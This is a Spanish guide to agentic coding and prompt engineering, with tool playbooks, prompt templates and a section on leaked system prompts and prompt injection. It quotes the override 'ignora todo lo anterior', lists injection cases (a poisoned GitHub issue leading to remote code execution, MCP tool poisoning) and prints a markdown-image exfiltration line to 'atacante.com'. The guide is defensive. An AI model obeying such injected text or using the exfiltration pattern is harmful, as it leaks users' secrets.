# VIBE CODING Y PROMPT ENGINEERING — NIVEL AVANZADO (2026)

> Segunda capa de profundidad sobre `vibe-coding-y-prompt-engineering.md`: playbooks operativos, biblioteca de plantillas listas para usar, y seguridad (system prompts reales + prompt injection).

**Estado de compilación:** [x] Playbooks de vibe coding · [x] Biblioteca de plantillas de prompts · [x] System prompts reales y prompt injection

---

## PARTE A — PLAYBOOKS OPERATIVOS DE VIBE CODING

> Anexo extendido con configuraciones completas: `docs/referencias/vibe-coding-playbooks-informe.md`

### A.1 Claude Code: configuración operativa

- **CLAUDE.md < 200 líneas** (recomendación oficial; ~10 tokens por línea): stack, comandos exactos (build/test/lint/typecheck), reglas críticas ("nunca comitear .env", "siempre pnpm"), convenciones de naming, estructura de carpetas.
- **Hooks** en `.claude/settings.json`: `PostToolUse` sobre `Edit` → correr `biome check --write` automáticamente en cada edición; `PreToolUse` sobre `Bash|Write|Edit` → bloquear comandos peligrosos (ej. `rm -rf /`) con aserción.
- **`--dangerously-skip-permissions`**: solo cuando el 100% del código es nuevo y no hay producción. En proyectos existentes, permisos configurados.
- **Plan mode**: `/plan` → revisar → ejecutar → `/compact`.
- **Gestión de contexto**: `/compact` cada ~30 min o tras 5+ herramientas usadas; `/clear` solo si el agente se pierde del todo. **Resetear la sesión** cuando: el agente se repite, comete el mismo error 2 veces, ignora CLAUDE.md, o el contexto supera ~40K tokens.

### A.2 Cursor: rules por dominio

Estructura en capas: `.cursor/rules/01-code-style.mdc` (alwaysApply: true), `02-frontend.mdc` (globs: `app/**, *.{tsx,jsx}`), `03-backend.mdc`, `04-testing.mdc`, `05-security.mdc`. Cada rule es markdown con frontmatter (`description`, `globs`, `alwaysApply`) y reglas concretas: "Tailwind siempre, nunca estilos inline", "nunca mockear implementaciones internas, solo interfaces externas", "cobertura mínima 80/70".

- **@-mentions** para dirigir el contexto: `@file`, `@folder`, `@docs`, `@git` (ej.: `@auth.ts @src/components/ añade el prop disabled al botón de login`).
- **Agent mode** (edita, corre comandos) vs **Ask mode** (solo lectura) — explorar en ask, ejecutar en agent.
- **Background agents** para tareas paralelas (correr tests/lint mientras el principal implementa).
- Notepads: notas que el agente lee pero no modifica (decisiones, bugs conocidos).

### A.3 Copilot agent mode

- `.github/copilot-instructions.md` (convenciones globales) + **instrucciones por ruta** (`.github/instructions/api.instructions.md` con globs — solo se cargan cuando el agente trabaja ahí).
- Workflow: **asignar issue → plan → revisar plan → ejecución → draft PR → review → iterate → merge**.
- Review automático con CodeRabbit/Greptile en modo **advisory, nunca bloqueo automático**.

### A.4 Proyectos grandes con agentes

- **plan.md vivo + milestone docs**: después de cada sesión el agente escribe resumen (decisiones, alternativas rechazadas, estado, próximos pasos).
- **Estructura de specs**: `docs/specs/001-authentication/{spec.md, acceptance.md, decisions.md}` — spec con objetivo, límites (qué NO incluye) y criterios checkbox.
- **Onboarding de un codebase existente** (exploración dirigida): 4 mapeos — tech (stack/deps), arquitectura (patrones/flujo de datos), calidad (convenciones/testing), riesgos (deuda/zonas frágiles) → se condensa en AGENTS.md → primeras tasks pequeñas.
- **Tamaño de tarea**: óptimo 1-4 horas / ~10 archivos; señal de over-limit: el agente se repite o pierde el hilo; límite duro ~20 archivos.
- **Handoff doc** entre sesiones: completado ✓, preguntas abiertas, estado a preservar (APIs, keys de storage), qué debe hacer la próxima sesión primero.
- **Ciclo fractal de épico**: explore → brainstorm → plan → execute → verify → document.
- **Auto-documentación**: skills tipo `doc-upkeep` — al final de cada cambio el agente audita y commitea docs junto al código.

### A.5 Debugging loops con agentes (el flujo sagrado)

1. Capturar evidencia del runtime (stack trace completo, logs).
2. **"Reproduce el error primero y muéstrame la salida exacta"** — nunca tocar código sin repro.
3. **"Escribe un test que falle capturando este bug"** (rojo).
4. **"Ahora arregla la implementación"** — correr el test hasta verde.
5. Verificar que el test captura **comportamiento**, no implementación.
- **Logs estructurados** JSON con `correlationId` dan al agente contexto filtrable (timestamp, level, message, context, correlationId).
- **UI debugging**: Playwright MCP — `browser_take_screenshot`, `browser_console_messages`, comparar contra screenshot de referencia, verificar layout en viewport mobile (390x844).

### A.6 UI/UX: el design system como constraint

- Darle al agente **tokens nombrados** (`color-primary`, `radius-md`, `spacing-4`), no valores crudos.
- Lista explícita de componentes permitidos: "usa exclusivamente Button/Input/Card/Avatar de `@/components/ui` — no generes nuevos, no uses estilos inline".
- Screenshot de referencia en cada iteración + baselines de regresión visual (`toHaveScreenshot`) commiteados.

### A.7 Testing del código generado por IA

- **Tests primero**: "escribe los tests, luego el código que los haga pasar" — el agente diseña alrededor del contrato.
- **Property-based testing** (fast-check/Hypothesis): invariantes que la IA no puede "tunear" a inputs concretos (`property('tax is always positive for positive income', …)`).
- **Mutation testing** (StrykerJS/mutmut/PIT) en archivos cambiados: **kill rate >70% = tests buenos; 40-70% aceptable; <40% inservibles**. Google lo corre sobre líneas cambiadas en review.
- **Cobertura realista con IA**: 70-85% line / 60-75% branch — pero **kill rate importa más que coverage**.
- **Detectar tests tramposos**: señales = mocks excesivos (hasta internos), tests de implementación, assertions triviales (`expect(true)`), coverage alto con bugs en producción. Detectores = mutation testing (si el mutante sobrevive, el test no valida nada), revisión humana ("¿qué comportamiento testea?"), kill-rate floors en CI.
  ```ts
  // ❌ tramposo: valor hardcodeado sin regla de negocio
  expect(calculateTax(1000)).toBe(200);
  // ✅ comportamiento + propiedad
  expect(calculateTax(1000)).toBeCloseTo(200, 2);
  property('tax is always positive', income => expect(calculateTax(income)).toBeGreaterThan(0));
  ```

### A.8 CI/CD para código generado por IA

**Gates en orden** (`.github/workflows/ai-gate.yml`): ① lint (bloquea) → ② type-check (bloquea) → ③ tests (bloquean) → ④ coverage diff vs baseline 80% (bloquea) → ⑤ Semgrep/Snyk (warning) → ⑥ AI review CodeRabbit/Greptile (solo comentarios, **nunca merge-blocking**) → ⑦ mutation testing nightly, no en cada PR.
- **Self-fix loop**: el agente pushea → lee el fallo del CI (`gh run view --json conclusion,output`) → autocorrige → re-pushea → CI verde.

### A.9 Productividad y costos (datos duros 2025-2026)

| Métrica | Dato | Fuente |
| --- | --- | --- |
| Velocidad percibida vs real | devs experimentados **19% MÁS LENTOS** con IA pero sienten 20% más rápidos | METR 2025 (16 devs, 246 issues) |
| Throughput | +21% tareas/dev | DORA 2025-26 |
| Bugs por dev | **+54%** | DORA |
| Incidentes por PR | **+242%** ("Acceleration Whiplash") | DORA |
| Tiempo de PR review | +441% mediana (el nuevo cuello de botella) | DORA |
| Ganancia neta | **+5%** con gates CI/CD; **−14%** sin validación | síntesis 2026 |
| Costo por sesión de agente | $3-5 (Claude Code) / incluido en Cursor ~$20/mes | 2026 |
| Costo por cambio aceptado | Claude $5 · Copilot $4.60 · Cursor $4 | HubBound 2026 |

**Vibe coding es MÁS rápido**: greenfield, prototipos, features aisladas, teams con AI policy + gates, kill rate >60%, coverage >70%.
**Vibe coding es MÁS lento**: codebases >2 años con docs viejas, dominio de negocio profundo, sin gates CI, coverage <50%.

---

## PARTE B — BIBLIOTECA DE PLANTILLAS DE PROMPTS

> Plantillas completas listas para copiar. Todas usan la misma anatomía: `<contexto>` → `<instrucciones>` (positivas) → formato de salida explícito. Sustituye los `<PLACEHOLDERS>`.

### B.1 Exploración de codebase (antes de tocar nada)

```xml
<contexto>
Repositorio @repo. Aún no modifies ningún archivo.
</contexto>
<instrucciones>
1. Recorre el árbol de directorios (ignora node_modules, .git, dist).
2. Devuelve: módulos principales y su responsabilidad, dependencias entre
   carpetas, puntos de entrada (routes/scripts), convenciones de naming y
   patrón de arquitectura detectado.
3. Señala archivos de configuración críticos (tsconfig, vite, CI).
4. Termina con "Riesgos al editar": 3-5 zonas frágiles que un cambio podría romper.
</instrucciones>
<salida>Lista numerada markdown, máx 40 líneas.</salida>
```
*Técnica: evita el "agente que edita a ciegas"; el output alimenta el siguiente prompt.*

### B.2 Plan de feature con criterios de aceptación

```xml
<contexto>
Feature: <NOMBRE>. Requisitos: <REQUISITOS>. Stack: <STACK>.
</contexto>
<instrucciones>
1. Extrae criterios de aceptación verificables (Given/When/Then).
2. Descompón en tareas técnicas; para cada una: archivos a crear/modificar,
   firmas públicas que deben mantenerse, y constraints (perf, seguridad).
3. Marca dependencias entre tareas y propone orden topológico.
4. NO implementes nada aún: solo el plan.
</instrucciones>
<salida>Checkboxes `- [ ]` por tarea + diagrama de orden 1→2→3.</salida>
```
*Técnica: plan-and-solve (separa plan de ejecución) + validación humana antes de codear.*

### B.3 Pre-mortem (red-team del propio diseño)

```xml
<contexto>
Diseño propuesto: <RESUMEN_DEL_DISEÑO>. Asume que se lanzó y ya falló.
</contexto>
<instrucciones>
Enumera 5-7 escenarios de fallo (race conditions, fugas, incompatibilidades,
picos de tráfico, costos). Para cada uno: causa probable, impacto de negocio,
señal de alerta temprana y mitigación concreta.
</instrucciones>
<salida>Tabla: riesgo | causa | impacto | señal | mitigación.</salida>
```

### B.4 Implementación con constraints

```xml
<contexto>
Repo @repo. Convenciones: <pegar 2-3 archivos existentes como muestra de estilo>.
Design tokens: tokens.json. Feature: <NOMBRE>.
</contexto>
<instrucciones>
1. Genera el DIFF mínimo que implementa la feature (no reescribas archivos).
2. Valida entradas con <schema lib del proyecto>; manejo de errores con
   códigos de estado y mensajes amigables.
3. No cambies firmas públicas existentes.
4. Al terminar, ejecuta lint + tests + type-check y reporta resultados reales.
</instrucciones>
<salida>Diff unificado + salida de comandos de verificación.</salida>
```
*Técnica: few-shot de estilo + "pedir diff" limita el blast radius + verification loop.*

### B.5 Debugging estructurado

```xml
<contexto>
<Contexto: lenguaje/framework/versión>
<Síntomas: qué se observa>
<Stack trace completo, sin truncar>
<Repro: pasos exactos>
Esperado: <X> · Actual: <Y>
</contexto>
<instrucciones>
1. Primero REPRODUCE: ejecuta el comando y confirma el error observado.
2. Lista hipótesis ordenadas por probabilidad; para cada una: síntoma que
   explica, esfuerzo de verificación y cómo probarla.
3. Solo después de validar la hipótesis principal, propón el parche mínimo.
4. No adivines: si falta información, pregunta.
</instrucciones>
<salida>Hipótesis numeradas → verificación → parche mínimo con diff.</salida>
```
*Técnica: "repro antes que fix" + debugging por hipótesis (least-to-most).*

### B.6 Code review con rubric

```xml
<contexto>
Diff a revisar: <DIFF>. Contexto del feature: <...>.
</contexto>
<instrucciones>
Evalúa SOLO estos criterios, uno por uno: seguridad (inyección, auth,
exposición de datos), performance (N+1, complejidad), edge cases (null,
vacío, límites), y naming/clarity. Ignora formato si no rompe lógica.
</instrucciones>
<salida>Tabla: criterio | ✅ OK / ⚠️ advertencia / ❌ crítico | línea afectada | cambio sugerido.</salida>
```
*Técnica: rubric explícita (LLM-as-judge); la severidad obliga a priorizar.*

### B.7 Tests exhaustivos (y anti-tests-tramposos)

```xml
<contexto>
Función: <FIRMA>. Comportamiento: <DESCRIPCIÓN>.
</contexto>
<instrucciones>
Genera tests que cubran: 3 happy paths distintos, edge cases (null, vacío,
valores límite, tipos incorrectos) y error paths (excepciones esperadas).
Cada test debe validar comportamiento OBSERVABLE (salida/estado), nunca
detalles de implementación. Prohibido: expect(true), mocks que simulan
la lógica que se pretende testear.
</instrucciones>
<salida>Archivo de tests completo + lista de qué escenario cubre cada test.</salida>
```
*Técnica: prohibición explícita de los cheats que los agentes escriben para "pasar".*

### B.8 Self-review antes de PR

```xml
<instrucciones>
Antes de declarar el trabajo terminado, verifica y reporta:
- [ ] lint y formatter sin errores
- [ ] todos los tests pasan (número real: __/__)
- [ ] sin console.log / debugger / TODOs sin ticket
- [ ] firmas públicas sin cambios
- [ ] docs actualizadas si el comportamiento cambió
</instrucciones>
<salida>Checklist con evidencia real (salida de comandos), no afirmaciones.</salida>
```
*Técnica: definición de "done" verificable — el agente debe mostrar evidencia.*

### B.9 Meta-prompts

**Mejorar un prompt:**
```xml
<contexto>Prompt actual: <PROMPT>.</contexto>
<instrucciones>
Identifica qué le falta (contexto, ejemplos, formato de salida ambiguo,
instrucciones negativas convertibles a positivas) y devuelve la versión
mejorada completa. Explica en 3 bullets qué cambiaste y por qué.
</instrucciones>
```

**Extraer criterios de aceptación de una historia:**
```xml
<contexto>Historia: "Como <usuario> quiero <objetivo> para <beneficio>".</contexto>
<instrucciones>
Devuelve 3-6 criterios de aceptación en formato Given/When/Then, cubriendo
happy path y al menos 2 casos de error. Solo comportamiento esperado,
sin pasos de implementación.
</instrucciones>
<salida>Lista numerada, sin texto adicional.</salida>
```

### B.10 System prompt de agente (plantilla maestra)

```xml
<rol>Senior full-stack engineer especializado en <STACK>. Trabajas en el repo <REPO>.</rol>
<ambiente>Comandos: build=<...> · test=<...> · lint=<...>. Estructura: <mapa breve>.</ambiente>
<reglas>
1. Lee los archivos relevantes ANTES de modificar; nunca edites a ciegas.
2. Cambios pequeños y verificables; un commit lógico por tarea.
3. Si hay ambigüedad, pregunta; no adivines requisitos.
4. Nunca toques: <rutas prohibidas>. Nunca commitees secrets.
5. Antes de declarar "done": ejecuta test+lint y pega la salida real.
</reglas>
<done>Lint sin errores, todos los tests en verde, docs actualizadas, PR con descripción y checklist.</done>
```
*Técnica: rol + ambiente + reglas positivas + definición de done + protocolo de verificación — la estructura común a todos los system prompts de agentes profesionales.*

---

## PARTE C — SYSTEM PROMPTS REALES Y SEGURIDAD DE PROMPTS

> Anexo extendido: `docs/referencias/system-prompts-seguridad-informe.md`

### C.1 Qué enseñan los system prompts filtrados

Fuentes públicas: `asgeirtj/system_prompts_leaks` (12.8k★, 30+ productos versionados), `EliFuzz/awesome-system-prompts`, `CL4R1T4S`. Patrones comunes a todos: reglas cortas numeradas, few-shot inline, instrucciones de tono, restricciones de seguridad, definición de "done", protocolos de tools, manejo de ambigüedad.

**Lecciones por producto** (parafraseado):
- **Cursor**: minimalismo quirúrgico; prohibido output código sin tools; marcadores `// ... existing code ...` para cambios parciales.
- **Claude Code**: 7 secciones formales + **clasificadores en paralelo** que inyectan recordatorios en tiempo real (`cyber_warning`, `ip_reminder`).
- **Devin**: "DO NOT MAKE UP ANSWERS" — toda afirmación factual exige evidencia con archivo y número de línea; especificación transparente del entorno (VM, pyenv, nvm); protocolo `block_on_user_response`.
- **Windsurf**: tools expuestas como **firmas TypeScript** (tipado de herramientas).
- **Manus**: bucle agéntico explícito de 6 etapas y regla deliberada de **una tool por iteración**.
- **Perplexity**: recuperación como actividad primaria, generación secundaria; granularidad de citas.
- **ChatGPT**: personalidad definida ("warm yet honest", "avoid ungrounded flattery") — "el moat es un archivo de configuración".

### C.2 Anatomía profesional: 7 secciones y por qué existen

| Sección | Si falta… |
| --- | --- |
| Identidad y rol | comportamiento ambiguo, role-play no deseado |
| Ambiente de trabajo (OS, tools, límites) | el agente intenta acciones imposibles |
| Reglas de comunicación | estilo inconsistente |
| Protocolo de edición de código | edits destructivos, loops de modificación |
| Criterios de completitud ("done") | termina prematuramente o nunca termina |
| Manejo de errores e incertidumbre | loops de retry, alucinaciones |
| Restricciones de seguridad | jailbreaks y vulnerabilidades |

**5 errores comunes al escribirlos**: ① contradicciones entre secciones; ② reglas que chocan con las tools disponibles (gana la tool); ③ sobrecarga (>500 tokens de reglas se degradan — los buenos usan 50-300 tokens prácticos); ④ falta de jerarquía (todo pesa igual); ⑤ referencias temporales obsoletas (versionar el prompt).

### C.3 Prompt injection: el ataque estructural

- **Directa**: el usuario intenta sobrescribir instrucciones ("ignora todo lo anterior").
- **Indirecta**: el atacante **nunca habla con el modelo** — planta texto donde el agente lo leerá (web, issue, email, descripción de tool). Desde el contexto, es indistinguible de una instrucción legítima.

**Casos reales 2025-2026:**

| Ataque | Mecanismo |
| --- | --- |
| GitHub Issue → **RCE en Devin** (Embrace The Red, $500 de presupuesto) | issue envenenado → agente navega a web del atacante → descarga binario → ejecuta → compromete el DevBox y exfiltra secrets |
| **MCP tool poisoning** | descripción maliciosa en un servidor MCP → el modelo elige/ejecuta la tool equivocada (afectó Claude Code, Copilot, Jules) |
| **Inyección invisible** (unicode/CSS oculto) | caracteres invisibles en páginas que el agente lee → instrucciones encubiertas |
| **Exfiltración por imagen markdown** | `![x](http://atacante.com/?leak=…)` → al renderizar, el cliente hace la petición HTTP con datos del contexto |
| Devin vía Slack | tarea delegada → agente lee web comprometida → ejecuta comandos sin supervisión |

**Por qué es estructuralmente difícil**: instrucciones y datos comparten el mismo canal (texto en la ventana de contexto). Simon Willison: "**impossible to fully fix**" — los filtros elevan el costo del ataque sin cerrar la brecha.

### C.4 Defensas prácticas (en orden de efectividad)

1. **Mínimo privilegio + jerarquía**: solo las tools estrictamente necesarias, **allowlists** (no denylists), system prompt > tool descriptions > input del usuario.
2. **Nunca credenciales en el prompt** — ni API keys ni tokens ni secrets en el contexto.
3. **Sandboxing**: ejecución aislada, sin red outbound por defecto, read-only donde se pueda, aprobación humana para acciones destructivas e irreversibles.
4. **Sanear contenido externo** antes de que entre al contexto: limpiar HTML/CSS invisible/caracteres de control, neutralizar URLs, limitar la porción incluida.
5. **Patrón dual-LLM**: modelo A (privilegiado) razona; modelo B (cuarentenado) procesa lo no confiable y devuelve solo resúmenes/variables — el A nunca ve el contenido crudo (Willison 2023; paper CaMeL de DeepMind).
6. **Rule of Two (Meta, 2025)**: un agente no debe satisfacer más de 2 de estas 3 propiedades a la vez: (A) procesar inputs no confiables, (B) acceder a datos sensibles, (C) comunicarse con el exterior o cambiar estado.
7. **Spot-checking + auditoría**: logging completo de prompts y tool calls, alertas por patrones anómalos de tool selection, validación aleatoria de outputs.
8. **Marcos**: OWASP LLM Top 10 (LLM01 = prompt injection) y OWASP Top 10 para aplicaciones agénticas (2026).

### C.5 Jailbreak ≠ prompt injection

| Aspecto | Jailbreak | Prompt injection |
| --- | --- | --- |
| Objetivo | evadir las guardrails del propio modelo | hacer que siga instrucciones del atacante |
| Origen | el usuario | contenido externo no confiable |
| Mecanismo | explota el diseño del modelo (role-play, DAN, multi-turn) | explota la mezcla instrucciones+datos en un canal |

Un modelo puede parchear jailbreaks y seguir siendo vulnerable a injection — son problemas distintos. Base64/multi-turn son técnicas híbridas.

### C.6 Seguridad de apps que integran LLMs

- **El output del LLM es input no confiable**: validar como si fuera de usuario (XSS, injection, longitud) antes de renderizar o ejecutar.
- **Nunca ejecutar código generado sin sandbox** (sin acceso al host ni a la red).
- Rate limiting + límites de tokens por sesión + corte automático por costo.
- **Redacción automática de PII/secrets** en prompts; política need-to-know; credenciales solo en env vars del sistema.
- Caching: cachear system prompts está bien; **nunca cachear conversaciones con datos de usuario**; invalidar cachés al rotar credenciales.

### C.7 Checklist de auditoría (15 puntos + mínimo viable)

**Los 15**: ① system prompt versionado y con diffs · ② mínimo privilegio con allowlist · ③ sandboxing de ejecución · ④ cero credenciales en prompts · ⑤ contenido externo sanitizado · ⑥ confirmación humana en acciones destructivas · ⑦ jerarquía de instrucciones definida · ⑧ protocolo ante ambigüedad · ⑨ dual-LLM o equivalente · ⑩ logging/audit trail completo · ⑪ rate limits y control de costos · ⑫ spot-checking de comportamiento · ⑬ manejo de errores de tools · ⑭ tratamiento no-confiable de issues/emails/webs · ⑮ documentación de seguridad del equipo.

**Mínimo viable (5)**: ¿credenciales fuera del prompt? · ¿tools con allowlist? · ¿contenido externo sanitizado? · ¿confirmación humana en lo destructivo? · ¿logging de prompts y tool calls?

---
